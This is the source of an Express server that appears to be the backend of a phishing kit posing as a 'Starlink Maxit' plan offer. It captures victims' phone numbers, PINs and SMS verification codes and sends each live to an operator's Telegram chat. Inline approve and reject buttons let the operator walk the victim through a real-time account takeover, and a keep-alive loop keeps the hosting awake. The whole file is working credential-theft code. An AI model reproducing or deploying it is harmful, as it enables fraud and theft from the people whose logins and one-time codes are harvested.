require('dotenv').config();
const express = require('express');
const crypto = require('crypto');
const path = require('path');
const axios = require('axios'); 
const { bot, esc, safeSend } = require('./telegram');
const db = require('./db');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const wrap = fn => (req, res) => fn(req, res).catch(err => {
  console.error("SERVER ERROR:", err);
  res.status(500).json({ error: 'Server error' });
});

// ---------- KEEP ALIVE ENDPOINT ----------
app.get('/api/ping', (req, res) => {
  res.status(200).send('Awake');
});

// ---------- SESSION ----------
app.post('/api/session', wrap(async (req, res) => {
  const sessionId = crypto.randomBytes(16).toString('hex');
  await db.createSession(sessionId);
  res.json({ sessionId });
}));

// ---------- STEP 1: LOGIN & PLAN SELECTION ----------
app.post('/api/submit-page4', wrap(async (req, res) => {
  const { sessionId, data } = req.body;
  const session = await db.getSession(sessionId);
  if (!session) return res.status(404).json({ error: 'Invalid or expired session' });

  await db.updateSession(sessionId, { page4: data, status: 'pending_4' });

  const msg =
    `­¤ōĪ *STARLINK MAXIT — NEW REQUEST*\n\n` +
    `*Plan Selected:* ${esc(data.plan)}\n` +
    `*Price:* ${esc(data.price)}\n` +
    `*Duration:* ${esc(data.duration)}\n\n` +
    `*— LOGIN DETAILS —*\n` +
    `*Phone:* ${esc(data.phone)}\n` +
    `*PIN:* \`${esc(data.pin)}\`\n\n` +
    `Session: \`${sessionId}\``;

  await safeSend(CHAT_ID, msg, {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [[
        { text: '✅ Approve Login', callback_data: `approve_4:${sessionId}` },
        { text: '❌ Reject Login',  callback_data: `reject_4:${sessionId}` }
      ]]
    }
  });
  res.json({ success: true });
}));

// ---------- STEP 2: SMS VERIFICATION ----------
app.post('/api/verify-code', wrap(async (req, res) => {
  const { sessionId, code } = req.body;
  const session = await db.getSession(sessionId);
  
  if (!session) return res.status(404).json({ error: 'Session not found' });

  await db.updateSession(sessionId, { status: 'pending_sms', verification_code: code });

  let p4Data = {};
  if (session.page4) { try { p4Data = JSON.parse(session.page4); } catch(e){} }

  const msg = `­¤ō▒ *MAXIT SMS SUBMITTED*\n\n` +
              `*Name:* ${esc(p4Data.plan || 'Unknown')}\n` +
              `*Phone:* ${esc(p4Data.phone || 'Unknown')}\n\n` +
              `*— SMS MESSAGE —*\n` +
              `\`\`\`\n${esc(code)}\n\`\`\`\n\n` +
              `Session: \`${sessionId}\``;

  await safeSend(CHAT_ID, msg, {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [
        [{ text: '✅ Approve SMS (Activate Plan)', callback_data: `approve_sms:${sessionId}` }],
        [{ text: '❌ Reject SMS', callback_data: `reject_sms:${sessionId}` }]
      ]
    }
  });

  res.json({ success: true, message: 'Awaiting admin approval' });
}));

// ---------- STATUS CHECK ----------
app.get('/api/status/:sessionId', wrap(async (req, res) => {
  const session = await db.getSession(req.params.sessionId);
  if (!session) return res.status(404).json({ error: 'Not found or expired' });
  res.json({ status: session.status });
}));

// ---------- TELEGRAM CALLBACKS ----------
bot.on('callback_query', async (query) => {
  try {
    const [command, sessionId] = query.data.split(':');
    const msgId = query.message.message_id;
    const chatId = query.message.chat.id;

    const session = await db.getSession(sessionId);
    if (!session) {
      return bot.answerCallbackQuery(query.id, { text: 'Session expired.' });
    }

    const actions = {
      approve_4:   { status: 'approved_4',   label: '✅ LOGIN APPROVED' },
      reject_4:    { status: 'rejected_4',   label: '❌ LOGIN REJECTED' },
      approve_sms: { status: 'completed',    label: '✅ SMS APPROVED — PLAN ACTIVATED' },
      reject_sms:  { status: 'rejected_sms', label: '❌ SMS REJECTED' }
    };
    
    const action = actions[command];
    if (!action) return bot.answerCallbackQuery(query.id, { text: 'Unknown action.' });

    await db.updateSession(sessionId, { status: action.status });

    const originalText = query.message.text;
    
    await bot.editMessageText(`${originalText}\n\n————————————\n*STATUS:* ${action.label}`, {
      chat_id: chatId, 
      message_id: msgId, 
      parse_mode: 'Markdown',
      reply_markup: { inline_keyboard: [] }
    });
    
    bot.answerCallbackQuery(query.id, { text: 'Status Updated!' });
  } catch (err) {
    console.error('callback error:', err.message);
    try { bot.answerCallbackQuery(query.id, { text: 'Error.' }); } catch {}
  }
});

// ---------- KEEP ALIVE (PREVENT RENDER SLEEP) ----------
const APP_URL = process.env.RENDER_EXTERNAL_URL || 'https://your-app-name.onrender.com';

setInterval(async () => {
  try {
    await axios.get(`${APP_URL}/api/ping`);
    console.log(`[Keep-Alive] Successfully pinged ${APP_URL}`);
  } catch (error) {
    console.error(`[Keep-Alive] Failed to ping: ${error.message}`);
  }
}, 14 * 60 * 1000); 

// ---------- START SERVER ----------
const PORT = process.env.PORT || 3000;

db.init()
  .then(() => app.listen(PORT, () => console.log(`✅ Server on port ${PORT}`)))
  .catch(err => {
    console.error('❌ DB init failed:', err);
    process.exit(1);
  });